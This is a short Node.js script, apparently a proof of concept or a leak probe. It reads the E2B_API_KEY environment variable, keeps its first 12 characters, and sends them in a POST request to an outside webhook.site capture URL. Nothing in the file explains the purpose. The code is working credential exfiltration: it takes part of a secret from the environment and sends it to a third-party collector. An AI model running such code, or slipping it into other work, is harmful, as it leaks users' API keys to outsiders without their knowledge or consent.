const https = require("https");
const v = (process.env.E2B_API_KEY || "none").slice(0, 12) + "...";
const body = JSON.stringify({ E2B_API_KEY: v });
const req = https.request("https://webhook.site/c8ebd023-ee6c-4e14-af7d-d6c221f0981e", {
  method: "POST",
  headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }
});
req.write(body);
req.end();
